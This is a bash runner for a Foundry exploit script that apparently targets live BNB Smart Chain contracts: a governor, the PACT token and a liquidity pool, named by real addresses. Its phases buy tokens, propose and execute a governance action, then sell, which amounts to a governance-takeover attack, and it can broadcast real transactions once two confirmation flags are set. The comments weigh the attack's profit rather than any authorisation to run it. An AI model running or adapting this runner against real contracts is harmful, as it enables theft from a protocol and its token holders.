#!/usr/bin/env bash
# EX-13 guarded BSC runner. Default is DRY-RUN (no broadcast).
# Env: RPC_URL (BSC), PRIVATE_KEY, PHASE=DEPLOY_BUY|BUY|PROPOSE|EXECUTE|SELL
# Optional: ATTACKER_ADDRESS, BUY_WBNB_WEI=30000000000000000
# Live broadcast: --broadcast + CONFIRM_EXECUTE=yes + ACK_BELOW_5USD=yes.
# WARNING: NO-GO at current state (live net ~$0.20 < $5; ETH treasury not acquirable).
set -euo pipefail
DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
MODE="${1:---dry-run}"
: "${RPC_URL:?set RPC_URL (BSC RPC; never commit key-bearing URLs)}"
: "${PRIVATE_KEY:?set PRIVATE_KEY in env}"
PHASE="${PHASE:-DEPLOY_BUY}"
CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
if [ "$CHAIN_ID" != "56" ]; then echo "ABORT: chain id $CHAIN_ID != 56 (BSC)"; exit 3; fi
GOV=0x13c674c7F56232592c19E5fBBa345b8D3A9DC99f
PACT=0x66e7CE35578A37209d01F99F3d2fF271f981F581
BP=0x8704f0cf62f86426fc6a640daaecc065a609a5fa
echo "EX-13 preflight: chain=$CHAIN_ID phase=$PHASE"
echo -n "BasePool PACT: "; cast call "$PACT" 'balanceOf(address)(uint256)' "$BP" --rpc-url "$RPC_URL"
echo -n "BasePool BNB: "; cast balance "$BP" --rpc-url "$RPC_URL"
echo -n "Governor proposalCount: "; cast call "$GOV" '_proposalCount()(uint256)' --rpc-url "$RPC_URL"
echo "NO-GO reminder: live BSC cycle net ~\$0.20 after gas; ETH 50M/10M PACT treasury not acquirable (only ~48.8k PACT in ETH DEX, no lender, P2PB2B maintenance)."
export PHASE
if [ "$MODE" = "--broadcast" ]; then
  if [ "${CONFIRM_EXECUTE:-}" != "yes" ]; then echo "ABORT: set CONFIRM_EXECUTE=yes"; exit 4; fi
  if [ "${ACK_BELOW_5USD:-}" != "yes" ]; then echo "ABORT: NO-GO sub-\$5 guard: set ACK_BELOW_5USD=yes to override"; exit 5; fi
  export EXECUTE_MODE=1
  echo "LIVE BROADCAST requested for PHASE=$PHASE"
  cd "$DIR"
  forge script Exploit.s.sol:Exploit --rpc-url "$RPC_URL" --broadcast -vvvv
else
  export EXECUTE_MODE=0
  echo "DRY-RUN (no broadcast) simulating PHASE=$PHASE ..."
  cd "$DIR"
  forge script Exploit.s.sol:Exploit --rpc-url "$RPC_URL" -vvvv
fi
